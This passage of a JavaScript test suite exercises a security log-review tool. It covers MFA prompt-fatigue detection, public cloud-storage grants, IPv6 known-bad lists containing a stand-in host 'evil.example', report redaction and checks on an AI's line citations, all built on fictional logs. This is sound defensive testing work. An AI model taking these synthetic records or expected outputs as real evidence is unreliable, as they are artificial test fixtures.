  assert.match(later(entra).title,/Microsoft Entra login/);assert.deepEqual(later(entra).evidence.map(e=>e.n),[1,2,3,4]);
  assert.deepEqual(entra.storylines,[]);assert.equal(shortAnswer(entra).title,'Sign-in after refused prompts');
  // A real approval is distinct from an observed completed login. Both remain exact.
  const approvalOnly=inspect([...three,approved()]);
  checkReview(approvalOnly);assert.deepEqual(prompt(approvalOnly).evidence.map(e=>e.n),[1,2,3,4]);
  assert.match(prompt(approvalOnly).summary,/later prompt approval.*no matching successful login/);assert.equal(shortAnswer(approvalOnly).title,'Sign-in prompts worth checking');
  assert.doesNotMatch(shortAnswer(approvalOnly).next.join(' '),/reset|block|isolate/i);
  const genuine=inspect([...three,approved(),login('04:00')]), f=later(genuine);
  assert.deepEqual(f.evidence.map(e=>e.n),[1,2,3,4,5]);assert.deepEqual(f.triggerLines,[5]);
  assert.equal(f.severity,3);assert.match(f.summary,/successful sign-in.*prompt approval was also recorded.*do not identify the person/);
  assert.deepEqual(genuine.storylines,[]);assert.equal(shortAnswer(genuine).title,'Sign-in after refused prompts');assert.equal(shortAnswer(genuine).level,'medium');
  assert.match(says(f),/successful sign-in.*person is not identified/);assert.doesNotMatch(toMarkdown(genuine),/which let.*attacker.*in|Reset the password and sessions/);
  assert.equal(whoLoggedIn(genuine.events,genuine.findings).find(x=>x.user===user).flaggedCount,1);
  const noApproval=inspect([...three,login()]);assert.match(later(noApproval).summary,/No specific prompt approval was established/);
  const tie=inspect([...three,approved(),login()]);assert.deepEqual(later(tie).evidence.map(e=>e.n),[1,2,3,5]);
  // Later same-scope success is retained even if later refused prompts exist.
  const laterRef=inspect([...three,login('02:30'),deny('04:00')]);assert.deepEqual(later(laterRef).evidence.map(e=>e.n),[1,2,3,4]);
  const unrelatedSent=inspect([sent('00:00',{client:{ipAddress:'192.0.2.1'}}),sent('00:00'),...three,login()]);
  assert.deepEqual(prompt(unrelatedSent).evidence.map(e=>e.n),[2,3,4,5]);
  // Missing/unknown/blank success fields are not actual provider authentication.
  for(const outcome of [null,{}, {result:'UNKNOWN'}, {result:''}]) {
    assert.notEqual(one(login('03:00',{outcome})).type,'Successful login');checkReview(inspect([...three,login('03:00',{outcome})]));
    assert.notEqual(one(approved('03:00',{outcome})).type,'Sign-in prompt approved');
  }
  for(const errorCode of [undefined,null,'',false,'bad']){
    const unknown=J(entraSign(errorCode,{createdDateTime:'2026-12-21T09:03:00Z'}));
    assert.notEqual(one(unknown).type,'Successful login');
    checkReview(inspect([entraDeny(0),entraDeny(1),entraDeny(2),unknown]));
  }
  const splitServices=inspect([...three,entraDeny(0),entraDeny(1),entraDeny(2),mswin]);
  assert.equal(splitServices.findings.filter(x=>x.rule.id==='mfa-prompts').length,1);assert.equal(splitServices.findings.filter(x=>x.rule.id==='mfa-worn-down').length,1);
  assert.match(later(splitServices).title,/Microsoft Entra/);
});

test('MFA sign-in review enters an attack storyline only with independent later same-scope evidence', () => {
  const initial=[deny('00:00'),deny('01:00'),deny('02:00'),okta('03:00','user.session.start')];
  const register=(at='04:00',extra={})=>okta(at,'user.mfa.factor.activate',extra);
  const inspect=rows=>{
    const raw=Array.isArray(rows)?rows.join('\n'):rows,p=parseLogs(raw),findings=runRules(p.events,DEFAULTS);
    return {...p,log:raw,name:'Synthetic provider evidence',cfg:DEFAULTS,notes:{},caseNotes:'',plan:{},verdicts:{},findings,storylines:reviewedStorylines(findings,p.events,DEFAULTS)};
  };
  const inStory=c=>c.storylines.some(s=>s.findings.some(f=>f.rule.id==='mfa-worn-down'));
  const real=inspect([...initial,register()]);
  assert.ok(inStory(real));const story=real.storylines.find(s=>s.findings.some(f=>f.rule.id==='mfa-worn-down'));
  assert.deepEqual(story.findings.find(f=>f.rule.id==='mfa-worn-down').triggerLines,[4]);
  assert.ok(story.findings.some(f=>f.rule.id==='mfa-registered'&&f.evidence[0].n===5));
  assert.match(narrate(story).map(p=>p.text).join(' '),/successful sign-in.*person is not identified/);
  const plan=responsePlan(story), restrict=plan.find(p=>p.text.includes('Okta network zone')), reset=plan.find(p=>p.text.includes('reset the credentials for pat@corp.example'));
  assert.match(restrict.text,/If the account owner did not recognize/);assert.equal(restrict.commands.length,0);
  assert.match(reset.text,/If the owner did not recognize/);assert.equal(reset.commands.length,0);
  for(const rows of [
    [...initial,register('02:59')],[...initial,register('03:00')],
    [...initial,register('04:00',{client:{ipAddress:'192.0.2.1'}})],
    [...initial,register('04:00',{actor:{type:'User',alternateId:'other@corp.example'}})],
    joinLogInputs([initial.join('\n'),register()]),
  ]){
    const c=inspect(rows);assert.ok(c.findings.some(f=>f.rule.id==='mfa-worn-down'));assert.ok(c.findings.some(f=>f.rule.id==='mfa-registered'));assert.ok(!inStory(c));
  }
  const support=real.findings.find(f=>f.rule.id==='mfa-registered'),login=real.findings.find(f=>f.rule.id==='mfa-worn-down');
  assert.ok(!reviewedStorylines(real.findings,real.events,DEFAULTS,{[support.id]:'benign'}).some(s=>s.findings.some(f=>f.rule.id==='mfa-worn-down')));
  assert.ok(!reviewedStorylines(real.findings,real.events,DEFAULTS,{[login.id]:'benign'}).some(s=>s.findings.some(f=>f.rule.id==='mfa-prompts')));
  // The independent registration is not dropped from Findings.
  assert.equal(real.findings.find(f=>f.id===support.id).evidence[0].raw,register());
});

test('repeated MFA records retain exact prior boundaries without per-login full scans', () => {
  const N=4096, events=[], refusal=one(deny('02:00')), equal=one(okta('02:00','user.session.start')), later=one(okta('03:00','user.session.start'));
  let reads=0;
  const add=e=>{const t=e.time.time;events.push({...e,n:events.length+1,time:{...e.time,get time(){reads++;return t;}}});};
  for(let i=0;i<N;i++)add(refusal);
  for(let i=0;i<N;i++)add(equal);
  add(later);
  const rule=RULES.find(r=>r.id==='mfa-worn-down'),got=rule.run(events,DEFAULTS);
  assert.equal(got.length,1);assert.equal(got[0].evidence.length,N+1);assert.deepEqual(got[0].focus.map(e=>e.n),[2*N+1]);
  assert.deepEqual(got[0].evidence.map(e=>e.n),[...Array.from({length:N},(_,i)=>i+1),2*N+1]);
  assert.ok(reads<N*150,`timestamp reads grew unexpectedly: ${reads}`);
  for(const cfg of [{...DEFAULTS,windowMin:'invalid'},{...DEFAULTS,failThreshold:0}])assert.deepEqual(rule.run(events,cfg),[]);
});

test('cloud storage exposure keeps provider, resource, context, clock and successful object reads exact', () => {
  const at=(time,action,params,extra={})=>aws(action,params,{eventTime:`2026-12-21T10:${time}Z`,...extra});
  const grant=(time='00:00',extra={})=>at(time,'PutBucketPolicy',bucketPolicy('*'),extra);
  const anon={type:'AWSAccount',accountId:'ANONYMOUS_PRINCIPAL'};
  const read=(time='01:00',extra={},params={bucketName:'files',key:'synthetic.txt'})=>at(time,'GetObject',params,{userIdentity:anon,sourceIPAddress:'203.0.113.9',...extra});
  const flags={BlockPublicAcls:true,IgnorePublicAcls:true,BlockPublicPolicy:true,RestrictPublicBuckets:true};
  const block=(time='02:00',extra={},config=flags)=>at(time,'PutBucketPublicAccessBlock',{bucketName:'files',PublicAccessBlockConfiguration:config},extra);
  const ggrant=(time='00:00',audience='allUsers',project='demo-project')=>gcloud('storage','storage.setIamPermissions','projects/_/buckets/files',grants({action:'ADD',member:audience,role:'roles/storage.objectViewer'})).replace('T10:00:00Z',`T10:${time}Z`).replace('projects/p/logs/',`projects/${project}/logs/`);
  const gremove=(time='02:00',project='demo-project')=>gcloud('storage','storage.setIamPermissions','projects/_/buckets/files',grants({action:'REMOVE',member:'allUsers',role:'roles/storage.objectViewer'})).replace('T10:00:00Z',`T10:${time}Z`).replace('projects/p/logs/',`projects/${project}/logs/`);
  const gread=(time='01:00',project='demo-project',extra={})=>gcloud('storage','storage.objects.get','projects/_/buckets/files/objects/synthetic.txt',{authenticationInfo:{principalEmail:'anonymous'},requestMetadata:{callerIp:'203.0.113.9'},...extra}).replace('T10:00:00Z',`T10:${time}Z`).replace('projects/p/logs/',`projects/${project}/logs/`);
  const inspect=rows=>{
    const raw=Array.isArray(rows)?rows.join('\n'):rows,p=parseLogs(raw),findings=runRules(p.events,DEFAULTS);
    return {...p,log:raw,name:'Synthetic storage',cfg:DEFAULTS,notes:{},caseNotes:'',plan:{},verdicts:{},findings,storylines:reviewedStorylines(findings,p.events,DEFAULTS)};
  };
  const find=(c,user='ivy.t')=>c.findings.find(f=>f.rule.id==='storage-public'&&f.key===user);
  const detail=(c,user)=>storageDetails(find(c,user))[0];
  const checkUnlinked=c=>{
    const f=find(c),d=detail(c);assert.deepEqual(f.evidence.map(e=>e.n),[1]);assert.equal(d.block,null);assert.deepEqual(storageReads([d]),[]);assert.equal(f.severity,3);
    assert.match(shortAnswer(c).text,/Current access is not established/);assert.doesNotMatch(shortAnswer(c).text,/successful anonymous object read record.*followed/);
  };
  const wrong=[grant(),read('01:00',{errorCode:'NoSuchKey'}),gremove()];
  const bad=inspect(wrong);checkUnlinked(bad);
  assert.deepEqual([bad.events[1].type,bad.events[1].outcome],['File access failed','failure']);
  assert.match(describeEvent(bad.events[1]),/failed.*No successful read/);
  assert.equal(bad.events[2].type,'Public access grant removed');
  checkUnlinked(inspect([grant(),read('01:00',{errorMessage:'Object unavailable'})]));
  checkUnlinked(inspect([grant(),read('01:00',{errorCode:'AccessDenied'})]));
  checkUnlinked(inspect([grant(),gread(),gremove()]));
  checkUnlinked(inspect([grant(),read('01:00',{}, {key:'files/synthetic.txt'})])); // missing bucket
  checkUnlinked(inspect([grant(),read('01:00',{}, {bucketName:'files'})])); // missing object
  checkUnlinked(inspect([grant(),read('01:00',{userIdentity:{type:'IAMUser',userName:'anonymous'}})])); // named account, not anonymous
  const simultaneous=inspect([grant(),read('00:00'),block('00:00')]);
  assert.deepEqual(find(simultaneous).evidence.map(e=>e.n),[1,3]);assert.equal(detail(simultaneous).block,null);assert.deepEqual(storageReads([detail(simultaneous)]),[]);assert.equal(find(simultaneous).severity,3);
  checkUnlinked(inspect([grant(),read('01:00',{awsRegion:'us-west-1'}),block('02:00',{awsRegion:'us-west-1'})]));
  const account={recipientAccountId:'111111111111'},other={recipientAccountId:'222222222222'};
  checkUnlinked(inspect([grant('00:00',account),read('01:00',other),block('02:00',other)]));
  checkUnlinked(inspect([grant('00:00',account),read(),block()]));
  checkUnlinked(inspect(joinLogInputs([grant(),[read(),block()].join('\n')])));
  const named=inspect(joinLogInputs([grant('00:00',account),[read('01:00',account),block('02:00',account)].join('\n')]));
  assert.deepEqual(detail(named).reads.map(e=>e.n),[3]);assert.equal(detail(named).block.n,4);
  // Two local-clock kinds cannot be substituted for one another.
  const p=parseLogs([grant(),read(),block()].join('\n'));
  p.events[0].time=parseTimestamp('Nov 30 10:00:00');
  p.events[1].time=parseTimestamp('2000-11-30T10:01:00');
  p.events[2].time=parseTimestamp('2000-11-30T10:02:00');
  const mixed=runRules(p.events,DEFAULTS).find(x=>x.rule.id==='storage-public');assert.deepEqual(mixed.evidence.map(e=>e.n),[1]);
  const genuine=inspect([grant('00:00',account),read('01:00',account),block('02:00',account)]);
  const f=find(genuine);assert.deepEqual(f.evidence.map(e=>e.n),[1,2,3]);assert.deepEqual(f.triggerLines,[1]);assert.equal(f.severity,4);
  assert.equal(detail(genuine).block.n,3);assert.deepEqual(detail(genuine).reads.map(e=>e.n),[2]);assert.match(f.summary,/Full public-access block recorded 2 min.*1 successful anonymous object-read/);
  assert.equal(shortAnswer(genuine).title,'Public-access block recorded');assert.match(shortAnswer(genuine).text,/Current access is not established/);
  const redacted=makeRedactor(genuine.events,genuine.lines);assert.doesNotMatch(genuine.lines.map(l=>redacted(l.raw)).join('\n'),/111111111111/);
  const later=inspect([grant(),block(),read('03:00')]), laterDetail=detail(later);
  assert.equal(laterDetail.block.n,2);assert.equal(laterDetail.blockChanged,true);assert.deepEqual(laterDetail.otherReads.map(e=>e.n),[3]);assert.deepEqual(laterDetail.reads,[]);
  assert.match(find(later).summary,/Later changes or reads.*around or after a later policy change/);assert.notEqual(shortAnswer(later).title,'Public-access block recorded');
  const weakening=inspect([grant(),block(),block('03:00',{}, {BlockPublicAcls:false})]);assert.equal(detail(weakening).blockChanged,true);
  const incomplete=inspect([grant(),block('02:00',{}, {BlockPublicAcls:true})]);checkUnlinked(incomplete);
  // Same resource name across storage kinds cannot borrow object reads or closure.
  const rds=at('00:00','ModifyDBSnapshotAttribute',{dBSnapshotIdentifier:'files',valuesToAdd:['all']},{eventSource:'rds.amazonaws.com'});
  const snapshots=inspect([rds,read(),block()]);assert.equal(detail(snapshots).kind,'rds-snapshot');assert.deepEqual(storageReads([detail(snapshots)]),[]);assert.equal(detail(snapshots).block,null);
  const both=inspect([grant(),rds,read(),block()]), scopes=storageDetails(find(both));
  assert.equal(scopes.length,2);assert.equal(scopes.find(o=>o.kind==='s3-bucket').block.n,4);assert.equal(scopes.find(o=>o.kind==='rds-snapshot').block,null);
  // Google IAM removal may affect a single binding; authenticated-only
  // grants do not prove anonymous access, and project scope stays exact.
  const google=inspect([ggrant(),gread(),gremove()]);
  assert.deepEqual(find(google,'ivy@shop.example').evidence.map(e=>e.n),[1,2,3]);
  assert.equal(detail(google,'ivy@shop.example').block,null);assert.equal(detail(google,'ivy@shop.example').removals[0].n,3);
  assert.match(find(google,'ivy@shop.example').summary,/Grant removal recorded; full privacy is not established/);
  const authOnly=inspect([ggrant('00:00','allAuthenticatedUsers'),gread()]);
  assert.deepEqual(storageReads([detail(authOnly,'ivy@shop.example')]),[]);assert.equal(shortAnswer(authOnly).title,'Broad signed-in access grant recorded');
  assert.doesNotMatch(shortAnswer(authOnly).text,/without signing in|anyone can download/);
  const missingObject=inspect([ggrant(),gread().replace('/objects/synthetic.txt','')]);assert.deepEqual(find(missingObject,'ivy@shop.example').evidence.map(e=>e.n),[1]);
  const otherProject=inspect([ggrant(),gread('01:00','other-project'),gremove('02:00','other-project')]);
  assert.deepEqual(find(otherProject,'ivy@shop.example').evidence.map(e=>e.n),[1]);
  assert.doesNotMatch(makeRedactor(google.events,google.lines)(google.lines[0].raw),/demo-project/);
  const failedG=inspect([ggrant(),gread('01:00','demo-project',{status:{code:5}}),gread('02:00','demo-project',{status:{code:'unknown'}})]);
  assert.deepEqual(find(failedG,'ivy@shop.example').evidence.map(e=>e.n),[1]);assert.ok(!failedG.events.slice(1).some(e=>e.type==='File accessed'&&e.outcome==='success'));
});

test('cloud storage read proof is not multiplied across actors or grant boundaries', () => {
  const principal=name=>({type:'IAMUser',userName:name,arn:`arn:aws:iam::1:user/${name}`});
  const grant=(at,user)=>aws('PutBucketPolicy',bucketPolicy('*'),{eventTime:`2026-12-21T10:${at}Z`,userIdentity:principal(user)});
  const read=at=>aws('GetObject',{bucketName:'files',key:'sample.txt'},{eventTime:`2026-12-21T10:${at}Z`,userIdentity:{type:'AWSAccount',accountId:'ANONYMOUS_PRINCIPAL'}});
  const c=analyze([grant('00:00','first'),read('00:10'),grant('00:20','second'),read('00:30')].join('\n'));
  const a=c.findings.find(f=>f.key==='first'&&f.rule.id==='storage-public'),b=c.findings.find(f=>f.key==='second'&&f.rule.id==='storage-public');
  assert.deepEqual(a.triggerLines,[1]);assert.deepEqual(b.triggerLines,[3]);
  assert.deepEqual(storageOpenings(a).map(e=>e.n),[1]);assert.deepEqual(storageReads(storageDetails(a)).map(e=>e.n),[2]);assert.deepEqual(storageReads(storageDetails(b)).map(e=>e.n),[4]);
  assert.deepEqual(a.evidence.map(e=>e.n),[1,2,3]);assert.deepEqual(b.evidence.map(e=>e.n),[3,4]);
  const tie=analyze([grant('00:00','first'),grant('00:00','second'),read('00:10')].join('\n'));
  for(const f of tie.findings.filter(f=>f.rule.id==='storage-public')) {
    assert.equal(f.severity,3);assert.deepEqual(storageReads(storageDetails(f)),[]);assert.deepEqual(f.evidence.map(e=>e.n),[1,2]);
  }
  // Bound actual timestamp reads and proof size without relying on cloud wall time.
  const N=2048, events=[], opening=one(grant('00:00','first')), access=one(read('00:10'));
  let touches=0;
  const add=(e,user,t)=>events.push({...e,user,n:events.length+1,time:{...e.time,get time(){touches++;return t;}}});
  for(let i=0;i<N;i++){const t=opening.time.time+i*2000;add(opening,'owner-'+i,t);add(access,'anonymous',t+1000);}
  const result=RULES.find(r=>r.id==='storage-public').run(events,DEFAULTS);
  assert.equal(result.length,N);
  assert.ok(result.every(h=>h.evidence.length<=3&&h.focus.length===1));
  assert.equal(result.reduce((n,h)=>n+h.evidence.filter(e=>e.type==='File accessed').length,0),N);
  assert.ok(touches<N*150,`timestamp reads grew unexpectedly: ${touches}`);
});

test('IPv6 list ranges use exact canonical boundaries, complete literals and bounded lookup',()=>{
  const list=readBadList([
    '2001:DB8:ABCD:1234::9/48','2001:db8:abcd::/48', // same network
    '2001:db8:1:2:ab8f::5/73','2001:db8::a/127','2001:db8::9/128','2001:DB8:0:0:0:0:0:9',
    '::ffff:192.0.2.7/120','https://[2001:db8::44]:443/a','198.51.100.0/24','evil.example'
  ].join('\n'));
  assert.deepEqual(list.nets6,['2001:db8:abcd::/48','2001:db8:1:2:ab80::/73','2001:db8::a/127','::ffff:c000:200/120']);
  assert.deepEqual([...list.ips],['2001:db8::9','2001:db8::44']);
  assert.deepEqual([list.size,list.skipped],[8,0]);
  const hit=t=>[...onBadList(t,list)];
  for(const [address,expected] of [
    ['2001:db8:abcd::',['2001:db8:abcd::/48']],
    ['[2001:DB8:ABCD:FFFF:FFFF:FFFF:FFFF:FFFF]:443',['2001:db8:abcd::/48']],
    ['2001:db8:abce::',[]],['2001:db8:abcc:ffff:ffff:ffff:ffff:ffff',[]],
    ['2001:db8:1:2:ab80::',['2001:db8:1:2:ab80::/73']],
    ['2001:db8:1:2:abff:ffff:ffff:ffff',['2001:db8:1:2:ab80::/73']],
    ['2001:db8:1:2:ab7f:ffff:ffff:ffff',[]],['2001:db8:1:2:ac00::',[]],
    ['2001:db8::a',['2001:db8::a/127']],['2001:db8::b',['2001:db8::a/127']],['2001:db8::c',[]],
    ['2001:0DB8:0:0:0:0:0:9',['2001:db8::9']],
    ['2001:db8::44.',['2001:db8::44']],
    ['[::ffff:192.0.2.255]:53',['::ffff:c000:200/120']],['::ffff:c000:200',['::ffff:c000:200/120']],
    ['::ffff:192.0.3.0',[]],['::ffff:192.0.2.999',[]],['2001:db8:abcd::9:invalid',[]],
    ['2001:db8:abcd:::9',[]],['2001:db8:abcd::gg',[]],['2026-12-27T09:10:11Z',[]],
    ['198.51.100.63',['198.51.100.0/24']],['http://cdn.evil.example/a',['evil.example']]
  ])assert.deepEqual(hit(address),expected,address);
  assert.deepEqual([...onBadList('::ffff:192.0.2.7',readBadList('::ffff:192'))],[],'do not match a valid-looking truncated part of a dotted IPv6 literal');
  const bad=readBadList(['::/0','2001:db8::/15','2001:db8::/129','2001:db8::/-1','2001:db8::/x','2001:::db8/48','::ffff:192.0.2.999/120','2001:db8::/9999'].join('\n'));
  assert.deepEqual([bad.size,bad.skipped],[0,8]);
  assert.deepEqual([...onBadList('2001:ffff:ffff:ffff:ffff:ffff:ffff:ffff',readBadList('2001::/16'))],['2001::/16']);
  assert.deepEqual([...onBadList('2002::',readBadList('2001::/16'))],[]);
  // Large same-prefix lists still need only one lookup per address/prefix,
  // not one comparison for each listed network. No wall-clock threshold.
  const large=readBadList(Array.from({length:4096},(_,i)=>`2001:db8:${i.toString(16)}:1::/64`).join('\n'));
  assert.equal(large.size,4096);assert.equal(large.v6ByBits.size,1);
  const group=large.v6ByBits.get(64), original=group.get.bind(group);let calls=0;
  group.get=key=>{calls++;return original(key);};
  assert.deepEqual([...onBadList('src=2001:db8:abc:1::23 dst=2001:db8:1000:1::23',large)],['2001:db8:abc:1::/64']);
  assert.equal(calls,2);
});

test('IPv6 list findings keep exact original proof and protect normalized ranges in every redacted report',()=>{
  const raw=[
    '2026-11-30T09:00:00Z web-01 sshd[1]: Accepted publickey for sam from 2001:0DB8:ABCD:0:0:0:0:9 port 40000 ssh2',
    '2026-11-30T09:01:00Z web-01 sshd[1]: Failed password for sam from 2001:db8:abce::9 port 40000 ssh2',
    '2026-11-30T09:02:00Z web-01 sshd[1]: Failed password for sam from 2001:db8:abcd::10 port 40000 ssh2',
    'unread address 2001:db8:ffff::1'
  ].join('\n');
  const list=readBadList('2001:DB8:ABCD:1234::9/48\n2001:db8:abcd::9/128\n2001:db8:ffff::/48\n2001:db8:abc1::/48');
  const parsed=parseLogs(raw),findings=runRules(parsed.events,{...DEFAULTS,badList:list}),storylines=reviewedStorylines(findings,parsed.events,DEFAULTS);
  const by=key=>findings.find(f=>f.rule.id==='on-list'&&f.key===key);
  const range=by('2001:db8:abcd::/48'), exact=by('2001:db8:abcd::9');
  assert.deepEqual(range.evidence.map(e=>e.n),[1,3]);assert.deepEqual(exact.evidence.map(e=>e.n),[1]);assert.equal(exact.severity,3);
  assert.equal(range.evidence[0].raw,raw.split('\n')[0]);assert.equal(by('2001:db8:ffff::/48'),undefined);
  assert.deepEqual(badListCoverage(list,findings,true).rows.map(r=>[r.value,r.lines]),[
    ['2001:db8:abcd::9',1],['2001:db8:abcd::/48',2],['2001:db8:ffff::/48',0],['2001:db8:abc1::/48',0]
  ]);
  const c={...parsed,log:raw,name:'Synthetic list scope',findings,storylines,listed:list.size,verdicts:{},notes:{},caseNotes:'',cfg:DEFAULTS};
  assert.match(shortAnswer(c).text,/2 of the 4 entries/);
  const fn=makeRedactor(c.events,c.lines), original=toMarkdown(c), md=fn(original);
  assert.match(original,/2001:db8:abcd::\/48/);assert.match(original,/2001:0DB8:ABCD:0:0:0:0:9/i);assert.match(md,/ip-\d+\/48/);
  const json=JSON.stringify(redactDeep(JSON.parse(toJSON(c,{redacted:true})),fn)), parts=answerParts(c,fn);
  for(const output of [md,json,toCSV(c,fn),toHTML(c,md),numberedLogText(c.lines,fn),findingEvidenceText(range,fn),JSON.stringify(toNavigator(c,fn)),JSON.stringify(parts),summaryCopies(c,fn).redacted]){
    assert.doesNotMatch(output,/2001:0?db8:/i,output.slice(0,500));
  }
  assert.equal(fn.reverse(fn(raw)),raw);
  assert.equal(fn('2001:db8:abcd::9'),fn('2001:0DB8:ABCD:0:0:0:0:9'),'canonical list address shares the recorded proof alias');
  assert.match(fn('on-list:2001:db8:abcd::/48; timestamp 2026-12-27T09:10:11Z'),/^on-list:ip-\d+\/48; timestamp 2026-12-27T09:10:11Z$/);
  assert.match(toJSON(c),/2001:0DB8:ABCD:0:0:0:0:9/,'original export retains recorded proof');
});

test('original portable case can explicitly include analyzed baseline/list; default and redacted never do',()=>{
  const s=SCENARIOS.find(x=>x.id==='breach'), log=s.text;
  const baseline=s.baseline+`\n<Event><System><EventID>4624</EventID><TimeCreated SystemTime='2026-12-18T08:00:00Z'/><Computer>baseline-only-marker</Computer></System><EventData><Data Name='TargetUserName'>fictional-admin</Data><Data Name='IpAddress'>192.0.2.80</Data></EventData></Event>\n `;
  const badList='203.0.113.42\r\n# private-list-marker\r\n';
  const check=(raw,base,list)=>{
    const p=parseLogs(raw), cfg={...DEFAULTS,baseline:base?.trim()?buildBaseline(parseLogs(prepare(base).text.trim()).events):null,badList:readBadList(list||'')};
    const findings=runRules(p.events,cfg);
    return {...p,findings,storylines:reviewedStorylines(findings,p.events,DEFAULTS)};
  };
  const p=check(log,baseline,badList), relevant=p.findings.filter(f=>f.rule.needsBaseline||f.rule.needsList);
  assert.deepEqual(relevant.map(f=>f.id).sort(),['baseline-command:deploy','baseline-login:deploy','on-list:203.0.113.42']);
  const verdicts=Object.fromEntries(relevant.map((f,i)=>[f.id,i===0?'benign':'confirmed'])), notes=Object.fromEntries(relevant.map(f=>[f.id,'Synthetic verification']));
  const c={...p,log,baseline,badList,name:'Synthetic case',cfg:DEFAULTS,verdicts,notes,plan:{},caseNotes:'Earlier notes'};
  const original=JSON.parse(toJSON(c)), openedDefault=importedCase(original);
  assert.equal(Object.hasOwn(original,'analysisInputs'),false);assert.equal(openedDefault.baseline,'');assert.equal(openedDefault.badList,'');
  assert.match(openedDefault.inputNotice,/Earlier baseline and known-bad list not restored/);
  assert.deepEqual(recheckVerdicts(check(openedDefault.raw,openedDefault.baseline,openedDefault.badList).findings,openedDefault.verdicts,openedDefault.reviewProofs,true),{verdicts:{},cleared:3});
  for(const text of [toJSON(c), toJSON(c,{includeInputs:'yes'}), toJSON(c,{redacted:true,includeInputs:true}), toMarkdown(c)]){
    assert.doesNotMatch(text,/baseline-only-marker|private-list-marker/);
  }
  const snapshot=snapshotCase(c);
  // The draft can change after the chooser snapshot; never export those new
  // inputs in place of the earlier analyzed evidence.
  c.baseline='uninvestigated baseline draft';c.badList='draft-list.example';
  const optInText=toJSON(snapshot,{includeInputs:true}), opted=JSON.parse(optInText);
  assert.equal(opted.schema,1);assert.deepEqual(opted.analysisInputs,{baseline,badList});
  assert.ok(prepare(optInText).converted>0,'normalizing a case file before JSON parsing would alter embedded XML');
  assert.doesNotMatch(optInText,/uninvestigated baseline draft|draft-list.example/);
  const reopened=importedCase(opted);
  assert.equal(reopened.raw,log);assert.equal(reopened.baseline,baseline);assert.equal(reopened.badList,badList);assert.equal(reopened.inputNotice,'');
  assert.deepEqual(reopened.notes,notes);
  assert.deepEqual(recheckVerdicts(check(reopened.raw,reopened.baseline,reopened.badList).findings,reopened.verdicts,reopened.reviewProofs,true),{verdicts,cleared:0});
  // A changed baseline/list cannot keep stale decisions merely because the
  // file carried the previous verdicts and proof.
  const changed=importedCase({...opted,analysisInputs:{baseline:log,badList:'other.example'}});
  assert.deepEqual(recheckVerdicts(check(changed.raw,changed.baseline,changed.badList).findings,changed.verdicts,changed.reviewProofs,true),{verdicts:{},cleared:3});
  const red=JSON.parse(toJSON(snapshot,{redacted:true,includeInputs:true}));
  assert.equal(Object.hasOwn(red,'analysisInputs'),false);assert.equal(Object.hasOwn(red,'reviewProofs'),false);
  const redInjected=importedCase({...red,analysisInputs:opted.analysisInputs,reviewProofs:opted.reviewProofs});
  assert.equal(redInjected.baseline,'');assert.equal(redInjected.badList,'');assert.deepEqual(redInjected.reviewProofs,{});
  assert.match(redInjected.inputNotice,/not restored/);
  const invalid=importedCase({...opted,settings:{failThreshold:99},custom:[{id:'injected'}],enabled:{'on-list':false},analysisInputs:{baseline:['not text'],badList:'a\n'.repeat(100001),custom:['injected']}});
  assert.equal(invalid.baseline,'');assert.equal(invalid.badList,'');assert.match(invalid.inputNotice,/not restored/);
  for(const k of ['settings','enabled','custom','analysisInputs'])assert.equal(Object.hasOwn(invalid,k),false);
});

test('AI citation ranges check every actually sent line and never green-light invalid or truncated ranges',()=>{
  const sent=Array.from({length:201},(_,i)=>({n:i+1,text:'fictional log record'}));
  const verify=text=>checkCitations(text,sent)[0];
  const good=verify('Recorded in L1-L201.');
  assert.equal(good.status,'supported');assert.equal(good.refs.length,201);
  const beyond=verify('Recorded in L1-L202.');
  assert.equal(beyond.status,'unknown-lines');assert.deepEqual(beyond.unknown,[202]);assert.equal(beyond.refs.length,201);
  const sparse=checkCitations('L1–L4 is the proof.',[{n:1,text:'one'},{n:4,text:'four'}])[0];
  assert.equal(sparse.status,'unknown-lines');assert.deepEqual(sparse.refs,[1,4]);assert.deepEqual(sparse.unknown,[2,3]);
  for(const claim of ['L5-L1 happened.','L0 was the evidence.','L1-L9999999999999999999 was the evidence.','L1-L2001 was the evidence.','L1-Lx was the evidence.','L1-L2typo was the evidence.','L1-L2-L3 was the evidence.','L1.7 was the evidence.']){
    const result=verify(claim);assert.equal(result.status,'unknown-lines',claim);assert.ok(result.invalid.length,claim);
  }
  const oversize=verify('L900000000-L900001999 was the evidence.');
  assert.equal(oversize.status,'unknown-lines');assert.equal(oversize.refs.length,0);assert.equal(oversize.unknown.length,20);assert.equal(oversize.moreUnknown,true);
  assert.equal(verify('Server compromised.').status,'uncited');
  assert.equal(verify('It worked').status,'uncited');
  assert.equal(verify('**The server is compromised**').status,'uncited');
  assert.equal(verify('**Server compromised:**').status,'uncited');
  assert.equal(verify('**Findings:**').status,'heading');
  assert.equal(verify('**Findings**').status,'heading');assert.equal(verify('## What happened').status,'heading');
  assert.equal(verify('Header').status,'heading');
  const max=Array.from({length:2000},(_,i)=>({n:i+1,text:'fictional'}));
  assert.equal(checkCitations('L1—L2000.',max)[0].refs.length,2000);
});

test('AI citation identifiers are whole literals, including invented IP/email/aliases and Unicode accounts',()=>{
  const rows=[
    {n:1,text:'viewer ip-10 user-20 host-30 secret-40 other alice-admin deployment 203.0.113.10 someone@example.invalid 2001:0db8:0:0::9'},
    {n:2,text:'alice deploy ip-1 user-2 host-3 secret-4 203.0.113.1 valid@example.invalid ::ffff:192.0.2.7'},
    {n:3,text:'𐐀alice alice.smith 203.0.113.19'}
  ];
  const known=['alice','deploy','ip-1','ip-10','user-2','host-3','secret-4','203.0.113.1','valid@example.invalid'];
  const aliases=/\b(?:ip|user|host|secret)-\d+\b/g;
  const check=t=>checkCitations(t,rows,known,aliases)[0];
  for(const id of ['ip-1','user-2','host-3','secret-4','alice','deploy','203.0.113.1','203.0.113.77','invented@example.invalid','2001:db8::10','secret-999']){
    const result=check(`${id} was mentioned (L1).`);assert.equal(result.status,'partial',id);assert.ok(result.missing.includes(id),id);
  }
  for(const id of ['ip-10','someone@example.invalid','2001:db8::9','203.0.113.10']){const r=check(`${id} was mentioned (L1).`);assert.equal(r.status,'supported',id+': '+r.missing.join(','));}
  for(const id of known.filter(x=>x!=='ip-10'))assert.equal(check(`${id}. (L2)`).status,'supported',id);
  assert.equal(check('ip-10. (L2)').status,'partial','the other alias does not support this claim');
  assert.equal(check('alice was named (L3).').status,'partial','a longer Unicode account is not alice');
  assert.equal(check('alice.smith (L3).').status,'supported','do not mistake a longer username for the known alice');
  assert.equal(check('192.0.2.7 was named (L2).').status,'partial','a dotted IPv6 tail is not a separate address');
